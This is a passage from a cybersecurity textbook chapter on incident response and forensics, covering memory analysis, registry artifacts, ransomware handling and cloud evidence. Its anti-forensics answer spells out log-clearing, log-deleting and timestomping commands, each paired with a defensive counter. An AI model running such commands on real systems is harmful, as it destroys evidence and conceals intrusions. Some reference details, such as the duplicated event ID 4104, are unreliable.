
**Jordan:** You look for the StopLogging API call in CloudTrail — but if they stopped logging before doing their damage, you won't see what they did during the blind period. This is why multi-account architectures matter. Security logs go to a separate dedicated logging account that the compromised production account has no write access to. Attackers compromise the prod account, try to stop logging, but they don't have access to the security account where the logs are stored. Defense in depth for logging.

**Alex:** Let's get back to the tension I feel on every engagement: speed vs. forensic preservation. The business is screaming to restore service. The client's CEO is breathing down their CISO's neck. But proper forensic preservation takes time. How do you handle that?

**Jordan:** It's a genuine tension and there's no perfect answer. My rule of thumb: you can almost always do both, just not simultaneously. Image the most critical systems first — 30 minutes for a memory dump, a few hours for a full disk image — and then let them restore. The key is setting expectations early. When I arrive on-scene, the first thing I tell the IR lead is: "Give me one hour before you touch this system. I will work fast. Then you can restore." Most business stakeholders agree to that. What they don't agree to is "we need this system offline for three weeks for forensic analysis."

**Alex:** And sometimes you really do have to choose.

**Jordan:** Yes, if it's a hospital and there's a patient in surgery who needs records, patient care wins. We document that we could not forensically preserve that system, explain why, and move on to the systems that CAN be preserved. Courts and regulators understand emergency situations. What they don't understand is "we didn't preserve anything because it was inconvenient."

**Alex:** One thing I want to explore — the analyst community sometimes gets precious about forensic purity in a way that isn't realistic in live IR.

**Jordan:** Totally agree. The academic ideal is that you never touch the original evidence, you work only from verified forensic copies, and every action is documented. The live IR reality is that you might be doing triage on a running system with tools you pushed over the network, making changes to volatile evidence as you go. That's okay — document what you did and why. "I ran Velociraptor agent on the live system to collect artifacts because the alternative was losing the data when the system was rebuilt" is a completely defensible statement. What you can't say is "I don't know what we did."

**Alex:** Sysmon — you mentioned it. If I could give clients one piece of advice for improving their forensic readiness, it would be to deploy Sysmon before an incident. Agree?

**Jordan:** Completely. Sysmon is free, from Microsoft, lightweight, and the forensic value is enormous. Event ID 1 (process creation) with full command line logging, Event ID 3 (network connection) tied to the originating process, Event ID 8 (remote thread creation — the injection event), Event ID 11 (file creation), Event ID 13 (registry value set). When you have Sysmon deployed and logs going to a SIEM, you have near-perfect visibility into endpoint behavior. When you're responding to an incident on a system with Sysmon logs, you can reconstruct exactly what happened minute by minute. Without Sysmon, you're squinting at Windows event logs and hoping for the best.

**Alex:** What about Velociraptor for live response at scale?

**Jordan:** Velociraptor changed how we do large-scale IR. In the old days, if you had 10,000 endpoints potentially affected, you'd have to visit each one or deploy agents one by one. Velociraptor lets you deploy an agent across the enterprise and then run VQL (Velociraptor Query Language) queries against all of them simultaneously. "Show me every endpoint that ran mimikatz.exe in the last 48 hours" — you get an answer in minutes across your whole fleet. "Show me every endpoint with an unusual scheduled task" — done. It fundamentally changes the scope question. Instead of sampling a few endpoints and hoping you got the right ones, you can hunt across everything.

**Alex:** Final topic: the psychological side of IR. We don't talk about this enough in the technical community.

**Jordan:** It's real. Major incidents — ransomware that takes down a company for weeks, a breach that exposed millions of customers' personal data — these are traumatic events. The IR team is under enormous pressure, working 16-hour days, sometimes for weeks. I've seen experienced analysts burn out. The "we'll sleep when it's over" mentality is counterproductive — exhausted analysts make mistakes. Call in your retainer firm to provide relief capacity. Rotate analysts through high-intensity tasks. Make sure someone is specifically designated to watch out for the team's wellbeing. And after the incident, debrief not just technically but personally — give the team space to process what happened.

---

## 10. Top 10 IR & Forensics Interview Questions

---

### Question 1: Walk me through the NIST IR lifecycle and what happens at each phase.

**Answer:**

The NIST SP 800-61 IR lifecycle consists of four phases: Preparation, Detection and Analysis, Containment/Eradication/Recovery, and Post-Incident Activity.

**Preparation** is everything that happens before an incident occurs. This includes developing an IR plan and policy, creating playbooks for common incident types (ransomware, BEC, data breach), assembling and training the IR team, deploying detection tools (SIEM, EDR, IDS), setting up communication channels for incident coordination, and establishing retainer relationships with external DFIR firms. Organizations that invest in preparation respond faster, make fewer mistakes, and recover more completely than those who improvise.

**Detection and Analysis** begins when something triggers an alert or is noticed by a user or SOC analyst. Detection sources include SIEM alerts, EDR telemetry, IDS/IPS alerts, user reports, and external notifications. Analysis determines whether the alert is real or a false positive, what happened, what systems are affected, and what the business impact is. Incidents are classified P1 through P4 based on severity. All findings are documented in a case management system throughout this phase.

**Containment, Eradication, and Recovery** address the active threat. Short-term containment stops the bleeding immediately — isolating affected systems, blocking malicious IPs, disabling compromised accounts. Long-term containment maintains stability while eradication is planned. Eradication removes the threat — malware removal, patching vulnerabilities, resetting credentials. Recovery restores business operations from clean backups or rebuilt systems, validated before reconnection to production. This phase requires balancing speed (business pressure to restore) against thoroughness (ensuring the threat is fully removed).

**Post-Incident Activity** captures lessons learned. A blameless post-mortem identifies root causes, detection gaps, and response failures. A formal report documents the investigation for legal, regulatory, and insurance purposes. Specific improvements are assigned to owners with deadlines. This phase closes the loop — each incident improves preparation for the next.

The lifecycle is intentionally circular: post-incident learnings feed back into improved preparation.

---

### Question 2: What is the order of volatility and why does it matter?

**Answer:**

The order of volatility is the sequence in which digital evidence should be collected, ranked from most volatile (disappears fastest) to least volatile (persists longest). The principle is: always collect the most ephemeral evidence first, because you cannot recover it after it is gone.

The order from most to least volatile is:
1. CPU registers and cache (lost in microseconds on context switch)
2. Kernel tables, ARP cache, routing tables (lost on reboot or network change)
3. RAM/memory (lost on reboot — contains running processes, encryption keys, network connections, and fileless malware)
4. Running processes and network connections (lost on reboot, but also change constantly)
5. Disk storage (persistent but modified by OS activity)
6. Remote logging and monitoring data (SIEM, EDR — stored remotely, very persistent)
7. Physical configuration and network topology (essentially static)

Why it matters: If you ignore the order of volatility and image the hard drive first, you waste two hours while memory evidence evaporates. Worse, if someone reboots the system during those two hours, all memory content is gone forever — including any fileless malware, active C2 connections, and possibly the encryption key for encrypted files.

Modern attacks make memory forensics increasingly critical. Fileless malware — code that runs entirely in memory without writing to disk — cannot be found by disk analysis. Ransomware operators are known to delete their malware after deployment, leaving only encrypted files and the ransom note. Memory forensics may be the only way to recover the ransomware binary and understand the attack.

In practice: arrive on scene, immediately acquire memory (15-30 minutes with WinPmem or LiME), collect volatile system state (netstat, process list, ARP cache — 5 minutes with a live response script), then proceed to disk imaging.

---

### Question 3: How do you perform memory forensics on a compromised Windows system?

**Answer:**

Memory forensics on a compromised Windows system follows a structured workflow: acquire, verify, analyze.

**Acquisition**: Use WinPmem (`winpmem_mini_x64_rc2.exe -o memory.raw`) or Magnet RAM Capture to create a raw memory dump. For remote acquisition, push the tool via your EDR or Velociraptor. Alternatively, if the system is a VM, take a snapshot — VMware creates a .vmem file containing memory. Always capture to external media or a network share to avoid modifying the evidence disk.

**Verification**: Hash the memory dump (SHA-256) and note the acquisition time. Memory dumps cannot be perfectly verified like disk images because memory changes constantly — that is expected. Document that the hash represents the dump as acquired.

**Analysis with Volatility 3**: Start with `windows.info` to confirm OS version and memory image validity. Then work through the key plugins:

`windows.pslist` and `windows.pstree` show all processes with parent-child relationships. `windows.psscan` scans pool allocations and may find processes hidden from the process list by a rootkit — comparing pslist vs. psscan output reveals hidden processes.

`windows.malfind` is the injection detector. It scans every process's virtual address space for executable memory in regions that are not backed by files on disk, or regions containing PE headers (MZ) where there should be none. This catches process hollowing, reflective DLL injection, and shellcode injection.

`windows.netstat` shows network connections — the process, remote IP, port, and state. Seeing `powershell.exe` with an established connection to an external IP is immediately suspicious.

`windows.cmdline` shows the command line arguments used to launch each process. Obfuscated PowerShell (`-enc <base64>`) shows up here.

`windows.dlllist --pid <pid>` lists DLLs loaded by a process. Malicious DLLs loaded from unusual paths or with random names are red flags.

`windows.registry.hivelist` and `windows.registry.printkey` allow registry access from memory — useful when the system is offline or you want to see the registry state at time of compromise.

After finding suspicious processes or memory regions, `windows.dumpfiles` and `windows.procdump` extract the suspicious code for further analysis via strings, hash lookup on VirusTotal, or sandbox submission.

---

### Question 4: What Windows registry keys are most valuable during a forensic investigation and why?

**Answer:**

Several registry locations provide exceptional forensic value:

**Persistence Keys** (`HKLM\SOFTWARE\Microsoft\Windows\CurrentVersion\Run` and the NTUSER.DAT equivalent) are the first place attackers establish persistence. Every value listed here runs automatically on startup or login. These are straightforward — any unexpected entry is immediately suspicious.

**ShimCache / AppCompatCache** (`HKLM\SYSTEM\CurrentControlSet\Control\Session Manager\AppCompatCache`) records every executable that has been run on the system, including the full file path and last modification timestamp. Critically, it retains entries even after the executable is deleted. An attacker who runs malware and then deletes it has already been recorded in ShimCache.

**Amcache.hve** (at `C:\Windows\AppCompat\Programs\Amcache.hve`) takes this further by recording the SHA1 hash of executed programs. This is uniquely powerful: even if an attacker changed the malware's filename, the hash is still there. You can look up the hash on VirusTotal without needing the actual file.

**BAM/DAM** (`HKLM\SYSTEM\CurrentControlSet\Services\bam\State\UserSettings\<SID>`) records execution timestamps per user, making it possible to determine not just that a program ran, but which user account ran it and exactly when.

**UserAssist** (`NTUSER.DAT\Software\Microsoft\Windows\CurrentVersion\Explorer\UserAssist`) records GUI program execution with run counts and timestamps, but the entries are ROT13-encoded — a gotcha that trips up less experienced analysts.

**USB History** (`HKLM\SYSTEM\CurrentControlSet\Enum\USBSTOR`) records every USB device ever connected, including the serial number, which can be linked to a specific physical device.

**Services** (`HKLM\SYSTEM\CurrentControlSet\Services`) is where malware installs itself as a service. Services with random names, services running from unusual paths (Temp, AppData), or services with no description are red flags.

All of these are best analyzed using Eric Zimmermann's free tools (Registry Explorer, ShimCacheParser, AmcacheParser) or RegRipper.

---

### Question 5: How do you detect process injection in memory?

**Answer:**

Process injection is a technique where malicious code is written into the memory space of a legitimate process and executed within that process's context. The goal is to hide malicious activity within trusted processes and inherit their permissions.

Detection relies on finding memory regions with properties inconsistent with legitimate code:

**Volatility windows.malfind** is the primary tool. It searches every process's virtual address space for memory that is:
- Marked executable (PAGE_EXECUTE, PAGE_EXECUTE_READWRITE)
- Not backed by a file on disk (VAD flag indicates no mapped file)
- Contains a PE header (MZ bytes) at an unexpected location

A legitimate DLL is loaded from disk and has a file path backing it. Injected code is either reflectively loaded (no disk file) or is raw shellcode. Malfind flags these regions and can dump them for analysis.

**Cross-referencing pslist vs. psscan**: A sophisticated rootkit may disconnect a process from the EPROCESS linked list that pslist traverses, making the process invisible to pslist but still discoverable by psscan (which walks pool allocations). Processes in psscan but not pslist are hidden — an indicator of a rootkit or advanced implant.

**Suspicious parent-child relationships** visible in `windows.pstree`: svchost.exe should always be parented by services.exe. explorer.exe should be parented by userinit.exe. cmd.exe spawned by Word.exe, or PowerShell spawned by an unusual parent, indicates injection or exploitation.

**windows.dlllist anomalies**: DLLs loaded from temp directories, DLLs with random names, or well-known DLL names loaded from unexpected paths (DLL hijacking) are detectable here.

**SSDT hooks** (`windows.ssdt`): Rootkits hook the System Service Descriptor Table to intercept system calls. Legitimate entries point into ntoskrnl.exe — entries pointing elsewhere indicate a rootkit hook.

After flagging suspicious memory with malfind, dump the region, extract strings, check for network indicators (URLs, IPs), run the dump through YARA rules, and submit the hash to VirusTotal.

---

### Question 6: What is the difference between a live response and a post-mortem forensic investigation?

**Answer:**

The distinction is fundamentally about whether the system is still running at the time of investigation.

**Live response** occurs while the system is powered on and running. This is the preferred approach in modern IR because it captures volatile evidence that cannot be recovered after the system is powered off. Live response collects: running processes and their memory, active network connections, open files and handles, command history from memory, logged-in users, encryption keys, and injected code that may never touch disk.

Live response tools like Velociraptor, Carbon Black, or even a custom PowerShell script collect this volatile state in real-time. The collection process itself slightly modifies the system (the collection tool runs as a process, writes to disk for output), but this is documented and accepted. The trade-off is speed vs. purity — you accept minimal evidence contamination to preserve volatile data.

Live response is ideal for enterprise IR where you need to rapidly triage many systems, and for catching fileless attacks where disk evidence is minimal.

**Post-mortem forensic investigation** (sometimes called "dead-box forensics") occurs after the system is powered off and an imaged copy is created. The investigator works from a forensic copy of the disk, examining the persistent file system evidence: logs, registry, prefetch, artifacts. No volatile data is available (it was lost when the system powered off).

Post-mortem investigation is legally cleaner — the evidence is a verified forensic copy with hash-validated integrity. It is appropriate when preservation for court is the primary concern, when the system must be returned to service (create an image, return the hardware), or when investigating historical events on a currently running system where you image without disrupting operations.

Modern IR typically combines both: live response first to capture volatile data and understand the current state, followed by disk imaging for thorough historical analysis. The two approaches are complementary, not exclusive.

---

### Question 7: How do you handle ransomware IR from first call to remediation?

**Answer:**

Ransomware IR follows a clear sequence, though the specifics vary by organization size and ransomware family.

**First call (0-30 minutes)**: When the first report comes in — "files are encrypted" — immediately classify as P1. Issue instructions: do NOT reboot, do NOT try to clean or decrypt, do NOT pay without consultation. Isolate affected systems by physically disconnecting from the network (pull the ethernet cable). Preserve powered-on state. Notify IR lead, legal counsel, and cyber insurance carrier simultaneously.

**Identification (30 min - 2 hours)**: Photograph ransom notes. Look at encrypted file extensions. Submit ransom note to id-ransomware.malwarehunterteam.com. Check no-ransom.org for free decryptors immediately — this step has saved organizations millions of dollars. Identifying the family (LockBit, BlackCat, Akira, etc.) helps predict attacker behavior and negotiation norms.

**Scope determination (2-8 hours)**: Deploy live response tools (Velociraptor, EDR) across the fleet. Identify all encrypted systems. Identify patient zero — which system was compromised first? Look at file encryption start times in the $UsnJrnl. Check if backup systems are affected. Check if domain controllers are affected (catastrophic). Assess Active Directory integrity. Pull EDR telemetry for the past 4-6 weeks — ransomware groups typically dwell for 2-4 weeks before deploying ransomware.

**Decision point**: Based on backup integrity, scope, and ransomware family, decide: restore from backup or rebuild. Consult legal on ransom payment considerations (sanctions screening, cyber insurance requirements). If backups are intact and less than 24-48 hours old, restoration is almost always better than paying.

**Recovery**: Stand up infrastructure in isolated network. Close the initial access vector (patch vulnerability, remove compromised credential, enforce MFA on RDP). Restore in priority order: domain controllers, core infrastructure, critical applications, workstations. Validate each system before reconnecting. Monitor intensively for 30-90 days.

**Post-incident**: Mandatory post-mortem. Implement preventive controls: immutable backups, network segmentation, EDR on all endpoints, MFA everywhere.

---

### Question 8: What is chain of custody and why is it critical in forensics?

**Answer:**

Chain of custody is the documented, chronological record of who collected, handled, transferred, and analyzed each piece of evidence. Every person who touches the evidence, and every action they took, is documented from the moment of collection until the evidence is presented in legal proceedings or destroyed.

A chain of custody document records: the case number, evidence item identifier, a detailed description of the evidence (make, model, serial number, physical condition), the hash values of digital evidence (both MD5 and SHA-256), the name and credentials of the collecting agent, the date, time, and location of collection, every subsequent transfer (who gave it to whom, when, why), and the storage conditions and location between transfers.

Chain of custody is critical for three reasons:

**Legal admissibility**: Courts evaluate whether evidence is authentic — that is, whether it is what it purports to be and has not been altered. A complete chain of custody provides the foundation for this authentication argument. Without it, opposing counsel can argue that the evidence could have been modified, fabricated, or contaminated between collection and presentation. While courts have discretion, broken chain of custody invites challenges that can exclude evidence entirely.

**Integrity verification**: Hash values (MD5 or SHA-256) recorded at collection and verified at every subsequent handling step provide mathematical proof that the evidence has not changed. If the hash after transfer matches the hash at collection, the evidence is identical. This is objective — no human judgment required.

**Accountability and transparency**: Chain of custody creates an audit trail of the investigation itself. This transparency is essential for credibility. When an analyst testifies as an expert witness, opposing counsel will ask exactly who had access to the evidence and when. Complete documentation demonstrates professionalism and rebuts allegations of tampering.

In practice: use pre-printed evidence labels, tamper-evident seals, and locked evidence storage. Photograph evidence at collection. Document everything in writing, contemporaneously (not from memory days later).

---

### Question 9: How does anti-forensics work and what techniques do attackers use to cover tracks?

**Answer:**

Anti-forensics encompasses any technique used to make digital forensic investigation more difficult, time-consuming, or impossible. Attackers range from doing nothing (careless script kiddies) to sophisticated operations that blend into normal system activity so thoroughly that investigation yields nothing definitive.

**Log tampering and deletion**: The most basic technique. Windows: `wevtutil cl Security` clears the Security event log. Linux: `echo > /var/log/auth.log` or `rm /var/log/auth.log`. Event ID 1102 (audit log cleared) is logged when Security log is cleared — but if the attacker clears System log too (Event ID 104), that reference is gone. Counter: ship logs to a remote SIEM immediately; attackers clearing local logs cannot erase what was already forwarded.

**Timestomping**: Modifying file timestamps to make malware appear old and legitimate, or to blend into surrounding files. Tools: Metasploit's timestomp module, PowerShell `(Get-Item malware.exe).LastWriteTime = "01/01/2019 00:00:00"`. Counter: compare `$STANDARD_INFORMATION` timestamps (easily modified) against `$FILE_NAME` timestamps (require low-level API access, rarely modified). Inconsistency between these two is a timestomping indicator.

**Secure deletion**: Overwriting files before deletion to prevent recovery. Tools: sdelete (Windows), shred (Linux). Counter: $UsnJrnl records the deletion event (file name, timestamp) even if content is overwritten. ShimCache may retain execution evidence even after the binary is deleted.

**Living off the land (LOLBins)**: Using built-in, signed operating system binaries for malicious purposes. certutil.exe to download files, regsvr32.exe to execute remote code, wmic.exe for lateral movement, mshta.exe to run malicious scripts. No malware to detect by hash. Counter: behavioral detection — these binaries doing unusual things (certutil downloading from external URLs, wmic executing code remotely) are anomalous regardless of being signed.

**Fileless attacks**: Malware that exists only in memory (PowerShell, WMI subscriptions, reflective DLL). Nothing to find on disk. Counter: memory forensics (Volatility), PowerShell script block logging (Event ID 4104), AMSI (Antimalware Scan Interface) telemetry, ETW (Event Tracing for Windows) process activity.

**Anti-forensics tools**: Metasploit's clearev module, CCleaner (legitimate tool often misused), Eraser, BleachBit. Some malware explicitly targets forensic tools — checking if Wireshark, Process Monitor, or Volatility is running, and changing behavior if detected.

**Encryption**: Encrypting files or communications. Counter: memory forensics may capture decryption keys; behavioral analysis identifies encryption activity even without keys.

---

### Question 10: How does cloud forensics differ from traditional on-premises forensics?

**Answer:**

Cloud forensics presents fundamentally different challenges compared to traditional on-premises investigation, requiring adapted methodologies and different expectations about what evidence is available.

**Hardware access**: On-premises, you physically control the hardware. You can pull a hard drive, attach a write blocker, and create a forensic image. In cloud, you share physical hardware with thousands of other customers. The cloud provider controls physical access. You cannot take a memory dump from the underlying physical server that hosts your EC2 instance.

**What you CAN do in cloud**: For IaaS (EC2, Azure VMs, GCE instances), you can snapshot the virtual disk (EBS snapshot in AWS) — this is your disk image equivalent. You can terminate and preserve instances. You can review cloud provider logs. For AWS: CloudTrail (API call logging), VPC Flow Logs (network metadata), GuardDuty (threat detection), S3 access logs, CloudWatch Logs. For Azure: Azure Monitor, Azure Activity Log, Microsoft Defender for Cloud, NSG Flow Logs.

**What you CANNOT do**: Memory forensics of cloud VMs requires installing an agent inside the instance before the incident (SSM Agent with run command in AWS). Serverless functions (Lambda, Azure Functions) are ephemeral — the execution environment is gone by the time you investigate. Container workloads may have no persistent storage. You cannot capture raw network packets at the physical network level (only flow data).

**Log availability and timing**: Cloud provider logs may have significant gaps. CloudTrail's data events (S3 object access, Lambda invocation) must be explicitly enabled and incur cost — many organizations do not enable them, creating blind spots. Logs may be delayed (CloudTrail can be up to 15 minutes delayed). Log retention periods must be configured; defaults are often short (90 days for many Azure logs).

**Jurisdiction and legal considerations**: Cloud data may reside in multiple regions and countries simultaneously. A single investigation may involve data subject to EU GDPR, US law, and local regulations depending on which region the data was stored in. Compelling cloud providers to preserve evidence often requires legal process (subpoenas), and cross-border requests require Mutual Legal Assistance Treaties.

**Shared responsibility model**: Security in cloud is shared between the provider and the customer. The provider secures the infrastructure; the customer secures their data and application configuration. Forensic evidence of a misconfiguration (public S3 bucket) versus a cloud provider infrastructure breach (extremely rare) is handled differently — the former is your problem to investigate, the latter is primarily the provider's responsibility.

**Best practices**: Enable all audit logging before incidents happen. Ship logs to a dedicated, access-controlled security account that your production workloads cannot modify. Use immutable log storage (S3 with Object Lock, Azure Immutable Blob Storage). Understand what evidence your cloud services generate and what is absent — so you know your gaps before you need to investigate.

---

*End of Chapter 22: Incident Response & Digital Forensics*

---

## Quick Reference Card

```
+--------------------------------------------------------------+
|              IR & FORENSICS QUICK REFERENCE                  |
+--------------------------------------------------------------+
|                                                              |
|  NIST IR PHASES: Prepare -> Detect -> Contain -> Learn       |
|                                                              |
|  ORDER OF VOLATILITY (collect FIRST):                        |
|  1. CPU/Cache  2. Kernel/ARP  3. RAM  4. Processes           |
|  5. Disk  6. Remote Logs  7. Physical Config                 |
|                                                              |
|  MEMORY ACQUISITION:                                         |
|  Windows: winpmem_mini_x64_rc2.exe -o memory.raw            |
|  Linux:   insmod lime.ko "path=/tmp/mem.lime format=lime"   |
|  VM:      Suspend = free memory dump                         |
|                                                              |
|  KEY VOLATILITY 3 PLUGINS:                                   |
|  windows.info       -> OS identification                     |
|  windows.pslist     -> Process list                          |
|  windows.psscan     -> Hidden process scan                   |
|  windows.malfind    -> INJECTION DETECTOR                    |
|  windows.netstat    -> Network connections                   |
|  windows.cmdline    -> Command line arguments                |
|  windows.dlllist    -> Loaded DLLs per process              |
|                                                              |
|  KEY WINDOWS ARTIFACTS:                                      |
|  Persistence: Run keys, Services, Scheduled Tasks            |
|  Execution: Prefetch, ShimCache, Amcache, BAM                |
|  User activity: UserAssist, RecentDocs, JumpLists, LNK       |
|  USB: USBSTOR registry key + setupapi.dev.log               |
|  Network: Browser history, cached DNS, ARP table            |
|                                                              |
|  KEY EVENT IDs:                                              |
|  4624 = Logon  4625 = Failed logon  4648 = Explicit creds   |
|  4688 = Process created  4698 = Scheduled task created      |
|  7045 = Service installed  1102 = Audit log cleared         |
|  4104 = PowerShell script block  4104 = Injection target    |
|                                                              |
|  KEY LINUX ARTIFACTS:                                        |
|  /var/log/auth.log  /etc/passwd  ~/.bash_history            |
|  /etc/crontab  ~/.ssh/authorized_keys  /proc/[pid]/exe      |
|  /tmp/ /dev/shm/ (malware staging)                          |
|                                                              |
|  RANSOMWARE IR:                                              |
|  1. Isolate (pull cable, don't power off)                   |
|  2. Identify family (id-ransomware.malwarehunterteam.com)   |
|  3. Check decryptors (no-ransom.org)                        |
|  4. Assess backups  5. Notify legal/insurance               |
|  6. Rebuild in isolation  7. Close initial access vector    |
|                                                              |
|  FORENSIC IMAGING:                                           |
|  dd if=/dev/sda of=image.dd bs=4096 conv=noerror,sync      |
|  dcfldd if=/dev/sda hash=sha256 of=image.dd                 |
|  ewfacquire -t /output/image /dev/sda                       |
|                                                              |
|  VERIFY: sha256sum image.dd == sha256sum of original        |
+--------------------------------------------------------------+
```

---

*Chapter 22 Complete | Next: Chapter 23 — Threat Intelligence & OSINT*
